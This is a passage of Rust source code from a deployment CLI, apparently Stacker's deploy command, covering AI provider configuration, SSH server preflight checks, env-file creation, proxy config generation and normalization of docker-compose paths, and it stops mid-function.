use std::convert::TryFrom;
use std::io::IsTerminal;
use std::path::{Path, PathBuf};
use std::time::Duration;

use crate::cli::ai_client::{
    build_prompt, create_provider, ollama_complete_streaming, AiTask, PromptContext,
};
use crate::cli::cloud_env;
#[cfg(test)]
use crate::cli::compose_targets::extract_compose_secret_target_services;
use crate::cli::config_bundle::{
    build_config_bundle, compose_relative_conflict, compose_relative_error,
};
use crate::cli::config_parser::{
    AiProviderType, CloudConfig, CloudOrchestrator, CloudProvider, DeployTarget, RegistryConfig,
    ServerConfig, StackerConfig,
};
use crate::cli::credentials::{CredentialStore, CredentialsManager, StoredCredentials};
use crate::cli::deployment_lock::DeploymentLock;
use crate::cli::error::{CliError, Severity};
use crate::cli::generator::compose::ComposeDefinition;
use crate::cli::generator::dockerfile::DockerfileBuilder;
use crate::cli::install_runner::{
    resolve_docker_registry_credentials, strategy_for, CommandExecutor, DeployContext,
    DeployResult, HookPolicy, ShellExecutor,
};
use crate::cli::notify;
use crate::cli::progress;
use crate::cli::stacker_client::{self, StackerClient};
use crate::console::commands::CallableTrait;
use crate::helpers::ip::extract_ipv4_from_text;
use crate::helpers::security_validator::validate_shell_scripts;
use crate::helpers::ssh_client;

/// Default config filename.
const DEFAULT_CONFIG_FILE: &str = "stacker.yml";

/// Output directory for generated artifacts.
const OUTPUT_DIR: &str = ".stacker";

fn parse_ai_provider(s: &str) -> Result<AiProviderType, CliError> {
    let json = format!("\"{}\"", s.trim().to_lowercase());
    serde_json::from_str::<AiProviderType>(&json).map_err(|_| {
        CliError::ConfigValidation(
            "Unknown AI provider. Use: openai, anthropic, ollama, custom".to_string(),
        )
    })
}

fn resolve_ai_from_env_or_config(
    project_dir: &Path,
    config_file: Option<&str>,
) -> Result<crate::cli::config_parser::AiConfig, CliError> {
    let config_path = match config_file {
        Some(f) => project_dir.join(f),
        None => project_dir.join(DEFAULT_CONFIG_FILE),
    };

    let mut ai = if config_path.exists() {
        StackerConfig::from_file(&config_path)?.ai
    } else {
        Default::default()
    };

    if let Ok(provider) = std::env::var("STACKER_AI_PROVIDER") {
        ai.provider = parse_ai_provider(&provider)?;
        ai.enabled = true;
    }

    if let Ok(model) = std::env::var("STACKER_AI_MODEL") {
        if !model.trim().is_empty() {
            ai.model = Some(model);
            ai.enabled = true;
        }
    }

    // Only apply STACKER_AI_ENDPOINT env var for ollama/custom — openai
    // and anthropic have well-known defaults that should not be overridden.
    if matches!(ai.provider, AiProviderType::Ollama | AiProviderType::Custom) {
        if let Ok(endpoint) = std::env::var("STACKER_AI_ENDPOINT") {
            if !endpoint.trim().is_empty() {
                ai.endpoint = Some(endpoint);
                ai.enabled = true;
            }
        }
    }

    if let Ok(timeout) = std::env::var("STACKER_AI_TIMEOUT") {
        if let Ok(value) = timeout.parse::<u64>() {
            ai.timeout = value;
            ai.enabled = true;
        }
    }

    if let Ok(generic_key) = std::env::var("STACKER_AI_API_KEY") {
        if !generic_key.trim().is_empty() {
            ai.api_key = Some(generic_key);
            ai.enabled = true;
        }
    }

    if ai.api_key.is_none() {
        match ai.provider {
            AiProviderType::Openai => {
                if let Ok(key) = std::env::var("OPENAI_API_KEY") {
                    if !key.trim().is_empty() {
                        ai.api_key = Some(key);
                        ai.enabled = true;
                    }
                }
            }
            AiProviderType::Anthropic => {
                if let Ok(key) = std::env::var("ANTHROPIC_API_KEY") {
                    if !key.trim().is_empty() {
                        ai.api_key = Some(key);
                        ai.enabled = true;
                    }
                }
            }
            _ => {}
        }
    }

    Ok(ai)
}

/// Populate `deploy.server` from the existing-server CLI flags
/// (`--server-host`, `--server-user`, `--server-ssh-key`) so a server can be
/// targeted without editing stacker.yml. CLI values take precedence over what
/// is already in the config, and this runs before the lockfile hydration so a
/// flag always wins over a stale lock. A no-op when no server flag was passed.
/// See GH #213.
fn hydrate_server_deploy_config_from_cli_overrides(
    config: &mut StackerConfig,
    overrides: &RemoteDeployOverrides,
) {
    if overrides.server_host.is_none()
        && overrides.server_user.is_none()
        && overrides.server_ssh_key.is_none()
    {
        return;
    }

    let mut server = config.deploy.server.clone().unwrap_or_default();
    if let Some(host) = &overrides.server_host {
        server.host = host.clone();
    }
    if let Some(user) = &overrides.server_user {
        server.user = user.clone();
    }
    if let Some(ssh_key) = &overrides.server_ssh_key {
        server.ssh_key = Some(PathBuf::from(ssh_key));
    }
    config.deploy.server = Some(server);
}

fn hydrate_server_deploy_config_from_lock(
    project_dir: &Path,
    config: &mut StackerConfig,
    deploy_target: DeployTarget,
) -> Result<(), CliError> {
    if deploy_target != DeployTarget::Server || config.deploy.server.is_some() {
        return Ok(());
    }

    if let Some(lock) = DeploymentLock::load_for_target(project_dir, "server")? {
        if let Some(server_cfg) = lock.to_server_config() {
            config.deploy.server = Some(server_cfg);
        }
    }

    Ok(())
}

fn fallback_troubleshooting_hints(reason: &str) -> Vec<String> {
    let lower = reason.to_lowercase();
    let mut hints = Vec::new();

    if lower.contains("npm ci") {
        hints.push(
            "npm ci failed: ensure package-lock.json exists and is in sync with package.json"
                .to_string(),
        );
        hints.push(
            "Try locally: npm ci --production (or npm ci) to see the full dependency error"
                .to_string(),
        );
    }
    if lower.contains("the attribute `version` is obsolete")
        || lower.contains("attribute `version` is obsolete")
    {
        hints.push("docker-compose version warning: remove top-level 'version:' from .stacker/docker-compose.yml".to_string());
    }
    if lower.contains("failed to solve") {
        hints.push("Docker build step failed: inspect the failing Dockerfile line and run docker build manually for verbose output".to_string());
    }
    if lower.contains("permission denied") || lower.contains("eacces") {
        hints.push("Permission issue detected: verify file ownership and executable bits for scripts copied into the image".to_string());
    }
    if lower.contains("no such file") || lower.contains("not found") {
        hints.push(
            "Missing file in build context: confirm COPY paths and .dockerignore rules".to_string(),
        );
    }
    if lower.contains("network") || lower.contains("timed out") {
        hints.push(
            "Network/timeout issue: retry build and verify registry connectivity".to_string(),
        );
    }
    if lower.contains("port is already allocated")
        || lower.contains("bind for 0.0.0.0")
        || lower.contains("failed programming external connectivity")
        || lower.contains("precheck_port_conflict")
        || lower.contains("already occupied")
    {
        hints.push("Port conflict: another process/container already uses this host port (for example 3000).".to_string());
        hints.push("Find the owner with: lsof -nP -iTCP:3000 -sTCP:LISTEN".to_string());
        hints.push("Then stop it (docker compose down / docker rm -f <container>) or change ports in stacker.yml".to_string());
    }
    if lower.contains("remote orchestrator request failed")
        && lower.contains("http error")
        && lower.contains("404")
        && (lower.contains("<!doctype html") || lower.contains("<html"))
    {
        hints.push("Remote orchestrator URL looks incorrect (received frontend 404 HTML instead of User Service JSON).".to_string());
        hints.push("If you logged in with /server/user/auth/login, deploy expects User Service base URL ending with /server/user.".to_string());
        hints.push("Try re-login with: stacker-cli login --auth-url https://dev.try.direct/server/user/auth/login".to_string());
    }
    if lower.contains("orphan containers") {
        hints.push("Orphan containers detected: run docker compose -f .stacker/docker-compose.yml down --remove-orphans".to_string());
    }
    if lower.contains("manifest unknown") || lower.contains("pull access denied") {
        hints.push(
            "Image pull failed: the configured image tag is not available in the registry"
                .to_string(),
        );
        if let Some(image) = extract_missing_image(reason) {
            hints.push(format!("Missing image detected: {}", image));
            hints.push(format!(
                "Build and tag locally: docker build -t {} .",
                image
            ));
            hints.push(format!(
                "If using a remote registry, push it first: docker push {}",
                image
            ));
        } else {
            hints.push("Build locally first (docker build -t <image:tag> .) or use an existing published tag".to_string());
        }
        hints.push("Alternative: remove app.image in stacker.yml so Stacker generates/uses a local build context".to_string());
    }

    if hints.is_empty() {
        hints.push("Run docker compose -f .stacker/docker-compose.yml build --no-cache for detailed build logs".to_string());
        hints.push("Inspect .stacker/Dockerfile and .stacker/docker-compose.yml for invalid paths and commands".to_string());
        hints.push(
            "If the issue is dependency-related, run the failing install command locally first"
                .to_string(),
        );
    }

    hints
}

fn extract_missing_image(reason: &str) -> Option<String> {
    for marker in ["manifest for ", "pull access denied for "] {
        if let Some(start) = reason.find(marker) {
            let image_start = start + marker.len();
            let tail = &reason[image_start..];
            let image = tail
                .split(|c: char| c.is_whitespace() || c == ',' || c == '\n')
                .next()
                .unwrap_or("")
                .trim_matches('"')
                .to_string();
            if !image.is_empty() {
                return Some(image);
            }
        }
    }
    None
}

fn ensure_env_file_if_needed(config: &StackerConfig, project_dir: &Path) -> Result<(), CliError> {
    let Some(env_file) = &config.env_file else {
        return Ok(());
    };

    let env_path = resolve_project_relative_path(project_dir, env_file);
    ensure_env_file_from_example(&env_path, "stacker.yml env_file")
}

fn resolve_project_relative_path(project_dir: &Path, path: &Path) -> PathBuf {
    if path.is_absolute() {
        path.to_path_buf()
    } else {
        project_dir.join(path)
    }
}

fn ensure_env_file_from_example(env_path: &Path, source: &str) -> Result<(), CliError> {
    if env_path.exists() {
        return Ok(());
    }

    let file_name = env_path.file_name().and_then(|name| name.to_str());
    let example_path = match file_name {
        Some(".env") => env_path.with_file_name(".env.example"),
        Some(name) => env_path.with_file_name(format!("{name}.example")),
        None => env_path.with_extension("example"),
    };

    if example_path.exists() && file_name == Some(".env") {
        if let Some(parent) = env_path.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::copy(&example_path, env_path)?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(env_path, std::fs::Permissions::from_mode(0o600))?;
        }
        eprintln!(
            "  Created {} from {} for {} (mode 0600 where supported)",
            env_path.display(),
            example_path.display(),
            source
        );
        return Ok(());
    }

    Err(CliError::ConfigValidation(format!(
        "Missing env file referenced by {source}: {}. Create it or, for the common .env case, add {} and rerun `stacker deploy`.",
        env_path.display(),
        example_path.display()
    )))
}

/// Collect `env_file` paths of a compose document. Relative paths resolve
/// against the **project root** (not the compose file's directory): Stacker
/// runs the compose from the project root, so root-relative is the only style
/// that matches the base. `../` escapes are rejected — see
/// [`append_env_file_value_paths`].
fn collect_compose_env_file_paths(
    compose_path: &Path,
    project_root: &Path,
) -> Result<Vec<PathBuf>, CliError> {
    let raw = std::fs::read_to_string(compose_path)?;
    let doc: serde_yaml::Value = serde_yaml::from_str(&raw)
        .map_err(|e| CliError::ConfigValidation(format!("Failed to parse compose file: {e}")))?;
    let compose_dir = compose_path.parent().unwrap_or(project_root);
    let mut paths = Vec::new();
    collect_compose_env_file_paths_from_doc(&doc, project_root, compose_dir, &mut paths)?;
    Ok(paths)
}

fn collect_compose_env_file_paths_from_doc(
    doc: &serde_yaml::Value,
    project_root: &Path,
    compose_dir: &Path,
    paths: &mut Vec<PathBuf>,
) -> Result<(), CliError> {
    let Some(services) = doc
        .as_mapping()
        .and_then(|root| root.get(serde_yaml::Value::String("services".to_string())))
        .and_then(serde_yaml::Value::as_mapping)
    else {
        return Ok(());
    };

    for service in services.values() {
        let Some(service_map) = service.as_mapping() else {
            continue;
        };
        let Some(env_file) = service_map.get(serde_yaml::Value::String("env_file".to_string()))
        else {
            continue;
        };
        append_env_file_value_paths(env_file, project_root, compose_dir, paths)?;
    }
    Ok(())
}

fn append_env_file_value_paths(
    value: &serde_yaml::Value,
    project_root: &Path,
    compose_dir: &Path,
    paths: &mut Vec<PathBuf>,
) -> Result<(), CliError> {
    match value {
        serde_yaml::Value::String(path) => {
            push_env_file_path(path, project_root, compose_dir, paths)?;
        }
        serde_yaml::Value::Sequence(values) => {
            for value in values {
                append_env_file_value_paths(value, project_root, compose_dir, paths)?;
            }
        }
        serde_yaml::Value::Mapping(map) => {
            if let Some(path) = map
                .get(serde_yaml::Value::String("path".to_string()))
                .and_then(serde_yaml::Value::as_str)
            {
                push_env_file_path(path, project_root, compose_dir, paths)?;
            }
        }
        _ => {}
    }
    Ok(())
}

/// Resolve one env_file path against the project root and reject `../`
/// escapes. Relative paths must be project-root-relative (the base Stacker
/// runs compose from); `../` would resolve outside the project. When the path
/// only makes sense relative to the compose file (`compose_dir`), the error
/// names the root-relative path to write instead.
fn push_env_file_path(
    path: &str,
    project_root: &Path,
    compose_dir: &Path,
    paths: &mut Vec<PathBuf>,
) -> Result<(), CliError> {
    let path_buf = PathBuf::from(path);
    if path_buf.is_absolute() {
        paths.push(path_buf);
        return Ok(());
    }
    // Reject `../` escapes: only root-relative (`./x` or `x`) is allowed.
    let rel = path.strip_prefix("./").unwrap_or(path);
    let conflict = compose_relative_conflict(project_root, project_root, compose_dir, path);
    if rel.starts_with("../") {
        let hint = conflict
            .as_ref()
            .map(|conflict| format!(" — write it as '{}'", conflict.compose_side()))
            .unwrap_or_default();
        return Err(CliError::ConfigValidation(format!(
            "env_file '{}' must be project-root-relative; '../' escapes are not allowed (env_file_outside_project){}",
            path, hint
        )));
    }
    if let Some(conflict) = conflict {
        return Err(compose_relative_error("env_file", path, &conflict, ""));
    }
    paths.push(project_root.join(path_buf));
    Ok(())
}

fn ensure_compose_env_files_if_needed(
    compose_path: &Path,
    project_root: &Path,
) -> Result<(), CliError> {
    for env_path in collect_compose_env_file_paths(compose_path, project_root)? {
        ensure_env_file_from_example(&env_path, "compose env_file")?;
    }
    Ok(())
}

/// SSH connection timeout for server pre-check (seconds).
const SSH_CHECK_TIMEOUT_SECS: u64 = 4;

/// Resolve the path to an SSH key, expanding `~` to the user's home directory.
fn resolve_ssh_key_path(key_path: &Path) -> PathBuf {
    let path_str = key_path.to_string_lossy();
    if path_str.starts_with("~/") {
        if let Ok(home) = std::env::var("HOME") {
            return PathBuf::from(home).join(&path_str[2..]);
        }
    }
    key_path.to_path_buf()
}

/// Try SSH connection to the server defined in `deploy.server` and return
/// the system check result. Returns `None` if no server section is configured
/// or if the SSH key cannot be read.
fn try_ssh_server_check(server: &ServerConfig) -> Option<ssh_client::SystemCheckResult> {
    let ssh_key_path = match &server.ssh_key {
        Some(key) => resolve_ssh_key_path(key),
        None => {
            // Try default SSH key locations
            let home = match std::env::var("HOME") {
                Ok(h) => PathBuf::from(h),
                Err(_) => {
                    eprintln!("  Cannot determine home directory for SSH key lookup");
                    return None;
                }
            };
            let candidates = [home.join(".ssh/id_ed25519"), home.join(".ssh/id_rsa")];
            match candidates.iter().find(|p| p.exists()) {
                Some(p) => p.clone(),
                None => {
                    eprintln!("  No SSH key specified and no default key found (~/.ssh/id_ed25519 or ~/.ssh/id_rsa)");
                    return None;
                }
            }
        }
    };

    let key_content = match std::fs::read_to_string(&ssh_key_path) {
        Ok(content) => content,
        Err(e) => {
            eprintln!("  Cannot read SSH key {}: {}", ssh_key_path.display(), e);
            return None;
        }
    };

    let rt = match tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
    {
        Ok(rt) => rt,
        Err(e) => {
            eprintln!("  Failed to initialize async runtime for SSH check: {}", e);
            return None;
        }
    };

    // CLI preflight against a server described in stacker.yml. There is no
    // database here to hold a pin, but there is a real user with a real
    // `~/.ssh/known_hosts`, so verify against that: `stacker` and `ssh` then
    // agree, and a rebuilt server is forgotten with `ssh-keygen -R <host>`.
    let result = rt.block_on(ssh_client::check_server(
        &server.host,
        server.port,
        &server.user,
        &key_content,
        Duration::from_secs(SSH_CHECK_TIMEOUT_SECS),
        &ssh_client::HostKeyPolicy::user_known_hosts(&server.host, server.port),
    ));

    Some(result)
}

/// Print a helpful message when the existing server is not reachable,
/// suggesting how to fix or proceed with a new cloud server.
fn print_server_unreachable_hint(server: &ServerConfig, check: &ssh_client::SystemCheckResult) {
    eprintln!();
    eprintln!("  ╭─ Existing server check failed ──────────────────────────────────╮");
    eprintln!("  │ Host: {}:{}", server.host, server.port);
    eprintln!("  │ User: {}", server.user);
    if let Some(ref err) = check.error {
        eprintln!("  │ Error: {}", err);
    }
    eprintln!("  ├─────────────────────────────────────────────────────────────────┤");
    eprintln!("  │ To deploy to this server, fix the connection issue and retry:   │");
    eprintln!("  │                                                                 │");
    if let Some(ref key) = server.ssh_key {
        eprintln!(
            "  │   ssh -i {} -p {} {}@{}",
            key.display(),
            server.port,
            server.user,
            server.host
        );
    } else {
        eprintln!(
            "  │   ssh -p {} {}@{}",
            server.port, server.user, server.host
        );
    }
    eprintln!("  │                                                                 │");
    eprintln!("  │ Or, to provision a new cloud server instead, remove the         │");
    eprintln!("  │ 'server' section from stacker.yml and re-run:                   │");
    eprintln!("  │                                                                 │");
    eprintln!("  │   stacker deploy --target cloud                                 │");
    eprintln!("  ╰─────────────────────────────────────────────────────────────────╯");
    eprintln!();
}

/// Render the config-file proxy's routing file (caddy `Caddyfile`, nginx
/// `conf.d`) next to the generated compose, from `proxy.domains`.
///
/// The synthesized caddy/nginx proxy service bind-mounts this file from the
/// compose directory. For `--target local` and `--target server` the tfa proxy
/// role never runs, so without this the mount points at a nonexistent path and
/// Docker silently creates an empty directory — the proxy then serves nothing.
/// This mirrors what the tfa caddy/nginx role renders on cloud deploys, so the
/// three targets produce identical routing. Traefik routes via labels and needs
/// no file; NPM has no file (routing lives in its DB) — both are no-ops here.
fn write_local_proxy_config(config: &StackerConfig, output_dir: &Path) -> Result<(), CliError> {
    use crate::cli::config_parser::ProxyType;
    use crate::cli::proxy_manager::{generate_caddy_server_block, generate_nginx_server_block};

    if config.proxy.domains.is_empty() {
        return Ok(());
    }

    match config.proxy.proxy_type {
        ProxyType::Caddy => {
            let mut content = String::new();
            // Optional global ACME email block (matches the tfa caddy role).
            if let Some(email) = config
                .install
                .inputs
                .get("admin_email")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                content.push_str(&format!("{{\n    email {}\n}}\n\n", email));
            }
            for domain in &config.proxy.domains {
                content.push_str(&generate_caddy_server_block(domain)?);
            }
            let path = output_dir.join("Caddyfile");
            std::fs::write(&path, content)?;
            eprintln!(
                "  Generated {}/Caddyfile from proxy.domains ({} site(s))",
                OUTPUT_DIR,
                config.proxy.domains.len()
            );
        }
        ProxyType::Nginx => {
            let mut content = String::new();
            for domain in &config.proxy.domains {
                content.push_str(&generate_nginx_server_block(domain)?);
            }
            // The nginx service mounts ./nginx/conf.d; nginx.conf includes *.conf.
            let conf_dir = output_dir.join("nginx").join("conf.d");
            std::fs::create_dir_all(&conf_dir)?;
            std::fs::write(conf_dir.join("stacker.conf"), content)?;
            eprintln!(
                "  Generated {}/nginx/conf.d/stacker.conf from proxy.domains ({} site(s))",
                OUTPUT_DIR,
                config.proxy.domains.len()
            );
        }
        _ => {}
    }
    Ok(())
}

/// Split a compose short-syntax bind spec (`source:target[:mode]`) into its
/// source and the remainder. Returns `None` for anonymous volumes (`- /data`)
/// and for specs without a separator.
fn split_bind_spec(spec: &str) -> Option<(&str, &str)> {
    let (source, rest) = spec.split_once(':')?;
    if source.is_empty() || rest.is_empty() {
        return None;
    }
    Some((source, rest))
}

/// Rewrite one relative path reference so it resolves against the project root
/// from the compose file's own directory.
///
/// * `local == true` (compose runs directly from `.stacker/`): project-authored
///   sources become `../path`, the same `..` convention already used for
///   `build.context`. Without this, Docker resolves `./config.yml` against
///   `.stacker/` and silently creates an **empty directory** where the file was
///   meant to be (BUGS: `./file` bind mounts break LOCAL deploys).
/// * `local == false` (cloud/server): the `../path` a previous local deploy may
///   have left behind is reverted to `./path` — the config bundle resolves
///   generated-compose references against the project root and the remote
///   compose runs from the project root, so `./` already means "project root"
///   there.
///
/// References that exist under `.stacker/` but not at the project root (the
/// rendered proxy config) always stay `./`-relative. Absolute paths, `~` paths
/// and named volumes are left untouched (`None` = no rewrite).
fn restage_relative_path(
    source: &str,
    compose_dir: &Path,
    project_root: &Path,
    local: bool,
) -> Option<String> {
    let rel = source
        .strip_prefix("./")
        .or_else(|| source.strip_prefix("../"))?;
    if rel.is_empty() || rel.starts_with("../") {
        // Escapes the project directory (e.g. `../../etc`) — leave alone.
        return None;
    }

    let stacked_only = compose_dir.join(rel).exists() && !project_root.join(rel).exists();
    let desired = if stacked_only || !local {
        format!("./{rel}")
    } else {
        format!("../{rel}")
    };
    (desired != source).then_some(desired)
}

/// Normalize relative bind-mount sources and `env_file` entries of one service
/// in a generated compose. Returns `true` when the document changed.
fn normalize_service_bind_sources(
    service_map: &mut serde_yaml::Mapping,
    compose_dir: &Path,
    project_root: &Path,
    local: bool,
) -> bool {
    // Platform-generated services (the synthesized proxy) mount files that live
    // in `.stacker/` and are intentionally compose-directory-relative.
    let scope = service_map
        .get(serde_yaml::Value::String("labels".to_string()))
        .and_then(serde_yaml::Value::as_mapping)
        .and_then(|labels| {
            labels.get(serde_yaml::Value::String(
                crate::helpers::stacker_labels::SCOPE.to_string(),
            ))
        })
        .and_then(serde_yaml::Value::as_str);
    if scope == Some(crate::helpers::stacker_labels::SCOPE_PLATFORM) {
        return false;
    }

    let mut changed = false;

    let volumes_key = serde_yaml::Value::String("volumes".to_string());
    if let Some(serde_yaml::Value::Sequence(volumes)) = service_map.get_mut(&volumes_key) {
        for volume in volumes.iter_mut() {
            match volume {
                serde_yaml::Value::String(spec) => {
                    let Some((source, rest)) = split_bind_spec(spec) else {
                        continue;
                    };
                    let Some(rewritten) =
                        restage_relative_path(source, compose_dir, project_root, local)
                    else {
                        continue;
                    };
                    *spec = format!("{rewritten}:{rest}");
                    changed = true;
                }
                serde_yaml::Value::Mapping(map) => {
                    let type_key = serde_yaml::Value::String("type".to_string());
                    if map.get(&type_key).and_then(|v| v.as_str()) != Some("bind") {
                        continue;
                    }
                    let source_key = serde_yaml::Value::String("source".to_string());
                    let rewritten = map
                        .get(&source_key)
                        .and_then(|v| v.as_str())
                        .and_then(|s| restage_relative_path(s, compose_dir, project_root, local));
                    let Some(rewritten) = rewritten else {
                        continue;
                    };
                    map.insert(source_key, serde_yaml::Value::String(rewritten));
                    changed = true;
                }
                _ => {}
            }
        }
    }

    let env_file_key = serde_yaml::Value::String("env_file".to_string());
    if let Some(value) = service_map.get_mut(&env_file_key) {
        let paths: Vec<&mut String> = match value {
            serde_yaml::Value::String(path) => vec![path],
            serde_yaml::Value::Sequence(items) => items
                .iter_mut()
                .filter_map(|item| match item {
                    serde_yaml::Value::String(path) => Some(path),
                    _ => None,
                })
                .collect(),
            _ => Vec::new(),
        };
        for path in paths {
            let Some(rewritten) = restage_relative_path(path, compose_dir, project_root, local)
            else {
                continue;
            };
            *path = rewritten;
            changed = true;
        }
    }

    changed
}

/// Re-root a `build.context` that was authored relative to the project root
/// (`app.path`, default `.`) so it resolves correctly from a compose file
/// living in `.stacker/`.
///
/// Returns `(compose_context, context_relative_to_project_root)`, or `None`
/// for absolute paths that need no rewriting. A context of `..` is returned
/// unchanged (it already points at the project root from `.stacker/`).
fn reroot_relative_context(context: &str) -> Option<(String, String)> {
    if Path::new(context).is_absolute() {
        return None;
    }
    let normalized = context.trim_start_matches("./");
    if normalized.starts_with("..") {
        // Already expressed relative to `.stacker/` (a previous normalization).
        return (context == "..").then(|| ("..".to_string(), ".".to_string()));
    }
    let root_rel = if normalized.is_empty() || normalized == "." {
        ".".to_string()
    } else {
        normalized.to_string()
    };
    let compose_context = if root_rel == "." {
        "..".to_string()
    } else {
        format!("../{root_rel}")
    };
    Some((compose_context, root_rel))
}

/// Compose resolves `build.dockerfile` relative to `build.context`. Given a
/// context path relative to the project root (`.` = the root itself), return
/// the value pointing at the generated `<root>/.stacker/Dockerfile`.
fn generated_dockerfile_ref(context_relative_to_root: &str) -> String {
    let depth = context_relative_to_root
        .split('/')
        .filter(|segment| !segment.is_empty() && *segment != ".")
        .count();
    let mut reference = String::new();
    for _ in 0..depth {
        reference.push_str("../");
    }
    reference.push_str(".stacker/Dockerfile");
    reference
}

/// Normalize the generated `.stacker/docker-compose.yml` in place.
///
/// Besides the obsolete `version:` key and `build.context`/`dockerfile`
/// rewrites, relative bind-mount sources are expressed relative to the project
/// root, because the compose file lives in `.stacker/` while every path in it
/// was authored in `stacker.yml` relative to the project root. See
/// [`restage_relative_path`] for the per-target direction of that rewrite.
///
/// `app_dockerfile` is `app.dockerfile` from `stacker.yml`: when it is set, the
/// generator never writes `.stacker/Dockerfile` (the user's own file is the
/// build input), so the `dockerfile:` rewrite must be skipped for it.
fn normalize_generated_compose_paths(
    compose_path: &Path,
    deploy_target: DeployTarget,
    app_dockerfile: Option<&Path>,
) -> Result<(), CliError> {
    let is_stacker_compose = compose_path
        .components()
        .any(|c| c.as_os_str() == OUTPUT_DIR);

    if !is_stacker_compose || !compose_path.exists() {
        return Ok(());
    }

    let raw = std::fs::read_to_string(compose_path)?;
    let mut doc: serde_yaml::Value = serde_yaml::from_str(&raw)
        .map_err(|e| CliError::ConfigValidation(format!("Failed to parse compose file: {e}")))?;

    let mut changed = false;
    let compose_dir = compose_path.parent().unwrap_or_else(|| Path::new("."));
    // Canonicalize so an invocation from outside the project directory still
    // resolves the project root correctly.
    let compose_dir = compose_dir
        .canonicalize()
        .unwrap_or_else(|_| compose_dir.to_path_buf());
    let project_root = compose_dir
        .parent()
        .map(Path::to_path_buf)
        .unwrap_or_else(|| compose_dir.clone());
    let local = matches!(deploy_target, DeployTarget::Local);

    if let serde_yaml::Value::Mapping(ref mut root) = doc {
        // Remove obsolete compose version key.
        if root
            .remove(serde_yaml::Value::String("version".to_string()))
            .is_some()
        {
            changed = true;
        }

        let services_key = serde_yaml::Value::String("services".to_string());
        if let Some(serde_yaml::Value::Mapping(services)) = root.get_mut(&services_key) {
            for (service_key, service_value) in services.iter_mut() {
                let service_name = service_key.as_str().unwrap_or("");
                let service_map = match service_value {
                    serde_yaml::Value::Mapping(m) => m,
                    _ => continue,
                };

                if normalize_service_bind_sources(service_map, &compose_dir, &project_root, local) {
                    changed = true;
                }

                let build_key = serde_yaml::Value::String("build".to_string());
                let build_val = match service_map.get_mut(&build_key) {
                    Some(v) => v,
                    None => continue,
                };

                let build_map = match build_val {
                    serde_yaml::Value::Mapping(m) => m,
                    _ => continue,
                };

                let context_key = serde_yaml::Value::String("context".to_string());
                let dockerfile_key = serde_yaml::Value::String("dockerfile".to_string());

                let current_context = build_map
                    .get(&context_key)
                    .and_then(|v| v.as_str())
                    .unwrap_or(".")
                    .to_string();

                let dockerfile = build_map
                    .get(&dockerfile_key)
                    .and_then(|v| v.as_str())
                    .map(|s| s.to_string());

                let dockerfile_points_to_stacker = dockerfile
                    .as_deref()
                    .map(|d| d.starts_with(".stacker/"))
                    .unwrap_or(false);

                if dockerfile_points_to_stacker
                    && (current_context == "." || current_context == "./")
                {
                    build_map.insert(
                        context_key.clone(),
                        serde_yaml::Value::String("..".to_string()),
                    );
                    changed = true;
                }

                if service_name == "app" {
                    // Build contexts are authored relative to the project root
                    // (`app.path`, default `.`) while the compose file lives in
                    // `.stacker/` — re-root them (`.` → `..`, `./backend` →
                    // `../backend`).
                    if let Some((compose_context, root_rel)) =
                        reroot_relative_context(&current_context)
                    {
                        if compose_context != current_context {
                            build_map.insert(
                                context_key.clone(),
                                serde_yaml::Value::String(compose_context),
                            );
                            changed = true;
                        }

                        // `.stacker/Dockerfile` only exists when `app.dockerfile`
                        // is unset (the generator skips it otherwise), and Compose
                        // resolves `dockerfile:` relative to `context`:
                        // - no `app.dockerfile` → point the build at the file
                        //   Stacker generates;
                        // - an explicit `app.dockerfile` → keep/restore the
                        //   configured path (it is relative to the project root
                        //   the context now points at), repairing a compose a
                        //   previous version rewrote to `.stacker/Dockerfile`.
                        let rewritten_dockerfile = match (app_dockerfile, dockerfile.as_deref()) {
                            (None, None | Some("Dockerfile") | Some("./Dockerfile")) => {
                                Some(generated_dockerfile_ref(&root_rel))
                            }
                            (Some(configured), Some(".stacker/Dockerfile")) => {
                                Some(configured.to_string_lossy().into_owned())
                            }
                            _ => None,
                        };

                        if let Some(rewritten) = rewritten_dockerfile {
                            build_map.insert(
                                dockerfile_key.clone(),
                                serde_yaml::Value::String(rewritten),
                            );
                            changed = true;
                        }
                    }
                }
            }
        }
    }

    if changed {
        let updated = serde_yaml::to_string(&doc).map_err(|e| {
            CliError::ConfigValidation(format!("Failed to serialize compose file: {e}"))
        })?;
        std::fs::write(compose_path, updated)?;
        eprintln!("  Normalized {}/docker-compose.yml paths", OUTPUT_DIR);
    }

    Ok(())
}

fn compose_env_keys(config: &StackerConfig) -> std::collections::HashSet<String> {
    let mut keys: std::collections::HashSet<String> = config.env.keys().cloned().collect();

    // Include policy-declared fields even when they are defined only in
    // app.environment or services[].environment rather than top-level env.
    if let Ok(contract) = serde_json::to_value(&config.config_contract) {
        if let Some(services) = contract.get("services").and_then(|v| v.as_object()) {
            for service in services.values() {
                if let Some(fields) = service.get("fields").and_then(|v| v.as_object()) {
                    for (name, policy) in fields {
                        let protected = matches!(
                            policy.get("mutability").and_then(|v| v.as_str()),
                            Some("generated") | Some("provided")
                        );
                        if protected {
                            keys.insert(name.clone());
                        }
                    }
                }
            }
        }
    }

    keys
}

/// The author's own `${VAR}` references, read from the unresolved `stacker.yml`.
///
/// Best-effort: an unreadable file simply yields no aliases, and the
/// parameteriser falls back to the compose key — the behaviour before aliases
/// existed. A deploy must not fail because this lookup could not be made.
fn env_reference_aliases_for(
    config_path: &std::path::Path,
) -> std::collections::HashMap<String, String> {
    std::fs::read_to_string(config_path)
        .map(|raw| crate::cli::generator::compose::env_reference_aliases(&raw))
        .unwrap_or_default()
}

/// A compose service that declares a `build:` section.
struct ComposeBuildService {
    name: String,
    /// The `image:` it also declares, if any — shown in the error so the user
    /// sees that the reference is already there and only `build:` is in the way.
    image: Option<String>,
}

/// Services carrying a `build:` section, in compose order.
fn collect_compose_build_services(
    compose_path: &Path,
) -> Result<Vec<ComposeBuildService>, CliError> {
    let raw = std::fs::read_to_string(compose_path)?;
    let doc: serde_yaml::Value = serde_yaml::from_str(&raw)
        .map_err(|e| CliError::ConfigValidation(format!("Failed to parse compose file: {e}")))?;

    let serde_yaml::Value::Mapping(root) = doc else {
        return Ok(Vec::new());
    };

    let services_key = serde_yaml::Value::String("services".to_string());
    let build_key = serde_yaml::Value::String("build".to_string());
    let image_key = serde_yaml::Value::String("image".to_string());

